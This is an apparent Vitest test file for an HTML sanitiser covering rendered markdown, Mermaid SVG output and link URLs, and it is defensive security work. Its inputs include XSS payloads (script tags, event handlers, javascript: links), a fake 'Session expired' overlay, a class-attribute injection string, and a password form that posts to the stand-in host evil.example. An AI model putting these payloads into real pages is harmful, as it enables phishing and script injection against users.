// @vitest-environment jsdom
import { describe, it, expect } from "vitest";
import DOMPurify from "dompurify";
import { sanitizeMarkdownHtml, sanitizeMermaidSvg, isSafeLinkUrl } from "./sanitize";
import { escapeHtml } from "./format";

function parse(html: string): HTMLElement {
  const div = document.createElement("div");
  div.innerHTML = html;
  return div;
}

describe("sanitizeMarkdownHtml", () => {
  it("drops <style> elements", () => {
    const out = sanitizeMarkdownHtml(DOMPurify, "<p>hi</p><style>body{display:none}</style>");
    expect(parse(out).querySelector("style")).toBeNull();
    expect(out).toContain("<p>hi</p>");
  });

  it("drops forms and their controls", () => {
    const out = sanitizeMarkdownHtml(
      DOMPurify,
      '<form action="https://evil.example/collect" method="post"><input name="password" type="password"><textarea></textarea><select><option>a</option></select><button formaction="https://evil.example">Go</button></form>',
    );
    const root = parse(out);
    expect(root.querySelector("form, input, textarea, select, option")).toBeNull();
    expect(out).not.toContain("evil.example");
  });

  it("drops inline styles that take an element out of the flow", () => {
    const out = sanitizeMarkdownHtml(
      DOMPurify,
      '<div style="position: fixed; inset: 0; z-index: 9999">Session expired</div><div style="color:red">ok</div>',
    );
    const divs = parse(out).querySelectorAll("div");
    expect(divs[0].getAttribute("style")).toBeNull();
    expect(divs[1].getAttribute("style")).toBe("color:red");
  });

  it("keeps what the renderer itself emits", () => {
    const html =
      '<div class="code-block-wrapper"><pre style="background:#24292e;color:#e1e4e8"><code class="language-ts">x</code></pre><button class="copy-code-btn" title="Copy"><svg width="14"></svg></button></div>' +
      '<div class="mermaid-block my-3">graph TD; A--&gt;B</div>' +
      '<div class="callout" style="background:#fff;border-left:4px solid red"><div style="font-weight:600">Note</div></div>';
    const root = parse(sanitizeMarkdownHtml(DOMPurify, html));
    expect(root.querySelector("button.copy-code-btn")).not.toBeNull();
    expect(root.querySelector("pre")!.getAttribute("style")).toContain("background");
    expect(root.querySelector("code.language-ts")).not.toBeNull();
    expect(root.querySelector(".mermaid-block")!.textContent).toBe("graph TD; A-->B");
    expect(root.querySelector(".callout")!.getAttribute("style")).toContain("border-left");
  });

  it("does not leave its hook installed", () => {
    sanitizeMarkdownHtml(DOMPurify, "<p>x</p>");
    const out = DOMPurify.sanitize('<div style="position:fixed">x</div>');
    expect(out).toContain("position:fixed");
  });

  it("keeps a hostile code fence language inside the class attribute", () => {
    // What the renderer builds for a fence whose info string closes the class
    const lang = 'x" style="transform:translateY(-100vh)';
    const html = `<pre><code class="language-${escapeHtml(lang)}">y</code></pre>`;
    const code = parse(sanitizeMarkdownHtml(DOMPurify, html)).querySelector("code")!;
    expect(code.getAttribute("style")).toBeNull();
    expect(code.getAttribute("class")).toBe(`language-${lang}`);
  });
});

describe("sanitizeMermaidSvg", () => {
  it("strips scripts and handlers but keeps diagram content", () => {
    const svg =
      '<svg id="m" xmlns="http://www.w3.org/2000/svg"><style>#m .node{fill:#eee}</style>' +
      '<script>alert(1)</script><g onclick="alert(2)"><rect width="10" height="10" onload="alert(3)"></rect>' +
      '<foreignObject width="50" height="20"><div xmlns="http://www.w3.org/1999/xhtml"><span class="nodeLabel">Start</span><img src="x" onerror="alert(4)"></div></foreignObject>' +
      '<a href="javascript:alert(5)"><text>link</text></a></g></svg>';
    const out = sanitizeMermaidSvg(DOMPurify, svg);
    expect(out).not.toMatch(/<script|onclick|onload|onerror|javascript:/i);
    const root = parse(out);
    expect(root.querySelector("svg style")).not.toBeNull();
    expect(root.querySelector("rect")).not.toBeNull();
    expect(root.textContent).toContain("Start");
  });
});

describe("isSafeLinkUrl", () => {
  it("allows web and mail links", () => {
    expect(isSafeLinkUrl("https://example.com")).toBe(true);
    expect(isSafeLinkUrl("http://example.com/x")).toBe(true);
    expect(isSafeLinkUrl("mailto:a@example.com")).toBe(true);
  });

  it("refuses script, data and local schemes, and garbage", () => {
    for (const u of ["javascript:alert(1)", "JAVASCRIPT:alert(1)", "data:text/html,x", "vbscript:x", "file:///etc/passwd", "blob:https://x/y", "not a url"]) {
      expect(isSafeLinkUrl(u)).toBe(false);
    }
  });
});
